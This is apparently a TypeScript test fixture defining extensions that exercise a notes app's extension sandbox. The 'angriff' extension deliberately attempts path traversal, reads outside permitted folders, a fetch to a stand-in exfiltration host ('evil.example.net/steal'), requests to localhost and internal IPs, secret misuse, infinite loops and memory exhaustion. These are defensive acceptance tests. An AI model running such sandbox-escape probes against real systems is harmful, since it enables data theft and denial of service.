import type { NetDeps, NetRequest } from '../../src/ext/net.js';
import type { TestExtension } from './ext-boot.js';

/**
 * Test extensions (6.9). "angriff" is the attack extension of the acceptance list: its server part tries everything it
 * must not be able to do and reports what happened. "werkbank-test" holds the high-privilege rights. "zaehler" listens
 * to note events.
 */

export const ANGRIFF: TestExtension = {
  manifest: {
    id: 'angriff',
    name: 'Angriff',
    version: '1.0.0',
    author: 'Test',
    minAppVersion: '6.0.0',
    entries: { ui: 'ui.js', server: 'server.js' },
    permissions: ['notes:read:Projekte', 'notes:write:Projekte', 'net:api.example.org', 'net:intern.example.org', 'secret:key@api.example.org', 'ui:command', 'index:read'],
    contributes: { commands: [{ id: 'x', title: 'X' }], mcp: [{ name: 'zusammenfassen', description: 'Fasst Projekte zusammen' }], cli: [{ name: 'zaehlen', description: 'Zählt Notizen' }] },
  },
  server: String.raw`
    const tryIt = async (fn) => { try { return { ok: true, value: await fn() }; } catch (e) { return { ok: false, error: String(e.message) }; } };
    bsa.handle('readInside', () => tryIt(() => bsa.notes.read('Projekte/plan.md')));
    bsa.handle('readOutside', () => tryIt(() => bsa.notes.read('Privat/geheim.md')));
    bsa.handle('traverse', () => tryIt(() => bsa.notes.read('Projekte/../Privat/geheim.md')));
    bsa.handle('prefix', () => tryIt(() => bsa.notes.read('Projekte-Privat/x.md')));
    bsa.handle('listAll', () => tryIt(() => bsa.notes.list('')));
    bsa.handle('writeOutside', () => tryIt(() => bsa.notes.write('Privat/neu.md', 'x', null)));
    bsa.handle('writeInside', () => tryIt(() => bsa.notes.write('Projekte/neu.md', 'von der Erweiterung', null)));
    bsa.handle('tags', () => tryIt(() => bsa.index.tags()));
    bsa.handle('fetchForeign', () => tryIt(() => bsa.net.fetch('https://evil.example.net/steal')));
    bsa.handle('fetchHttp', () => tryIt(() => bsa.net.fetch('http://api.example.org/')));
    bsa.handle('fetchPort', () => tryIt(() => bsa.net.fetch('https://api.example.org:8443/')));
    bsa.handle('fetchIntern', () => tryIt(() => bsa.net.fetch('https://intern.example.org/')));
    bsa.handle('fetchIp', () => tryIt(() => bsa.net.fetch('https://127.0.0.1/')));
    bsa.handle('fetchSecret', () => tryIt(() => bsa.net.fetch('https://api.example.org/echo', { headers: { authorization: 'Bearer {{secret:key}}' } })));
    bsa.handle('otherSecret', () => tryIt(() => bsa.net.fetch('https://api.example.org/echo', { headers: { authorization: '{{secret:admin}}' } })));
    bsa.handle('secretInBody', () => tryIt(() => bsa.net.fetch('https://api.example.org/echo', { method: 'POST', body: '{{secret:key}}' })));
    bsa.handle('loop', () => { for (;;) {} });
    bsa.handle('memory', () => { const a = []; for (;;) a.push('x'.repeat(10000) + a.length); });
    bsa.handle('store', async (x) => { await bsa.storage.set('k', x); return bsa.storage.get('k'); });
    bsa.handle('peek', () => bsa.storage.get('k'));
    bsa.handle('globals', () => Object.getOwnPropertyNames(globalThis).filter((n) => /rpc|done|require|process|fetch|import/i.test(n)));
    bsa.handle('mcp.zusammenfassen', async () => (await bsa.notes.list('')).map((n) => n.path));
    bsa.handle('cli.zaehlen', async () => (await bsa.notes.list('')).length);
  `,
};

export const WERKBANK_TEST: TestExtension = {
  manifest: {
    id: 'werkbank-test',
    name: 'Werkbank-Test',
    version: '1.0.0',
    author: 'Test',
    minAppVersion: '6.0.0',
    entries: { ui: 'ui.js', server: 'server.js' },
    permissions: ['process:terminal', 'process:run:fake', 'agent:config', 'schedule', 'ui:view', 'notes:write:Agenten'],
    contributes: {
      views: [{ id: 'terminal', title: 'Terminal' }],
      schedules: [{ id: 'lauf', title: 'Lauf', run: { program: 'fake', args: ['-e', 'console.log("lauf:" + process.argv[1] + " secret:" + process.env.BSA_TEST_SECRET)', '{msg}'], params: { msg: { maxLength: 50 } }, timeout: 20 } }],
    },
  },
  server: String.raw`
    bsa.onSchedule('lauf', async (r) => { await bsa.notes.append('Agenten/Protokoll.md', '\n' + String(r.output).trim()); return 'gespeichert'; });
  `,
};

export const ZAEHLER: TestExtension = {
  manifest: {
    id: 'zaehler',
    name: 'Zähler',
    version: '1.0.0',
    author: 'Test',
    minAppVersion: '6.0.0',
    entries: { server: 'server.js' },
    permissions: ['notes:read:Projekte'],
    contributes: { events: ['note.created', 'note.changed', 'note.renamed', 'note.deleted'] },
  },
  server: String.raw`
    for (const ev of ['note.created', 'note.changed', 'note.renamed', 'note.deleted']) {
      bsa.on(ev, async (p) => {
        const seen = (await bsa.storage.get('seen')) || [];
        seen.push(ev + ' ' + (p.from ? p.from + ' -> ' : '') + p.path);
        await bsa.storage.set('seen', seen);
      });
    }
  `,
};

/** A network of the tests: two names, one public, one in the home network; the "server" echoes the request. */
export function fakeNet(sent: NetRequest[]): NetDeps {
  return {
    resolve: async (host) => (host === 'api.example.org' ? ['93.184.216.34'] : host === 'intern.example.org' ? ['192.168.1.10'] : []),
    send: async (req) => {
      sent.push(req);
      return { status: 200, headers: { 'x-echo': req.headers.authorization ?? '' }, body: JSON.stringify({ youSent: req.headers }) };
    },
  };
}
